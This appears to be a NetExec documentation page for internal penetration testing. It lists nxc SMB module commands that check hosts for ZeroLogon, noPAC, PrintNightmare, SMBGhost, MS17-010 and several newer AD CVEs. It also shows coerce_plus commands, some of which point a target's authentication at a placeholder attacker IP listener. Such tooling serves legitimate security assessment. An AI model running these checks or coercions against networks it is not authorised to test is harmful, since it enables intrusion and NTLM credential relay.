---
description: Check if host is vulnerable
---

# Scan for Vulnerabilities

## Scan for Vulnerabilities

When you start your internal pentest, these are the first modules you should try:

#### ZeroLogon

```bash
nxc smb <ip> -u '' -p '' -M zerologon
```

#### noPAC

```bash
nxc smb <ip> -u 'user' -p 'pass' -M nopac
```

{% hint style="warning" %}
You need a credential for noPAC a vulnerability check.
{% endhint %}

#### PrintNightmare

```bash
nxc smb <ip> -u '' -p '' -M printnightmare
```

#### SMBGhost

```bash
nxc smb <ip> -u '' -p '' -M smbghost
```

#### MS17-010 (Not tested outside LAB environment)

```bash
nxc smb <ip> -u '' -p '' -M ms17-010
```

#### Enumerate CVEs

Checks whether a host is still vulnerable to a set of known CVEs. Currently supported:

| CVE | Name | What it checks |
| --- | --- | --- |
| CVE-2025-33073 | NTLM Reflection | Reflective NTLM relay back to the originating host for SYSTEM-level code execution over SMB. |
| CVE-2025-58726 | Ghost SPN | SPN-handling flaw letting an attacker bypass SMB/LDAP signing via a crafted service principal name. |
| CVE-2025-54918 | NTLM MIC Bypass | Strips/forges the NTLM Message Integrity Check so a relayed auth survives signing checks. |
| CVE-2025-53779 | BadSuccessor | Abuse of dMSA "successor" linkage to escalate to the privileges of a target account. |
| CVE-2024-49019 | EKUwu / ESC15 | Default v1 certificate templates allow requesting a cert with an arbitrary EKU (e.g. client auth) for impersonation. |
| CVE-2026-54121 | Certighost | ADCS flaw allowing certificate-based takeover without normal enrollment rights. |
| CVE-2026-27912 | ResetNightmare | Unauthorized password reset against a target principal. |
| CVE-2026-70229 | LDAP Signing Bypass (KB5126646) | Cross-user re-authentication bypass: enforcing LDAP signing alone does **not** stop an NTLM relay to LDAP on an unpatched DC. |

```bash
nxc smb <ip> -u 'user' -p 'pass' -M enum_cve
```

{% hint style="warning" %}
You need a credential for some of the vulnerability checks.
{% endhint %}


Or, try them all at once! Just list each one: `-M zerologon -M printnightmare`

## Scan for Coerce Vulnerabilities

You can check for coerce vulnerabilities such as PetitPotam, DFSCoerce, PrinterBug, MSEven and ShadowCoerce using the coerce\_plus module. You can also use credentials to check for these vulnerabilities. By default the LISTENER ip will be set to localhost, so no traffic will appear on the network.

```bash
nxc smb <ip> -u '' -p '' -M coerce_plus
```

If a vulnerability is found, you can set a LISTENER ip to coerce the connection.

```bash
nxc smb <ip> -u '' -p '' -M coerce_plus -o LISTENER=<AttackerIP>
```

To run all exploit methods at once, add the ALWAYS=true option, otherwise it will stop if the underlying RPC connection reports a successful coercion.

```bash
nxc smb <ip> -u '' -p '' -M coerce_plus -o LISTENER=<AttackerIP> ALWAYS=true
```

You can also check for a specific coerce method by specifying it:

```bash
nxc smb <ip> -u '' -p '' -M coerce_plus -o METHOD=PetitPotam
```

{% hint style="success" %}
Instead of using the `METHOD` option, you can use its short form `M`. Similarly, the argument `LISTENER` can be shortened to `L`.

This also applies to the names of the vulnerabilities when specifying a method.

M=p // Invalid, as both petitpotam and printerbug start with ‘p’ so modules give an error

M=pr // Matches printerbug

M=pe // Matches petitpotam

M=dfs // Matches dfscoerce
{% endhint %}

Check out what other modules are available via `nxc <protocol> -L`
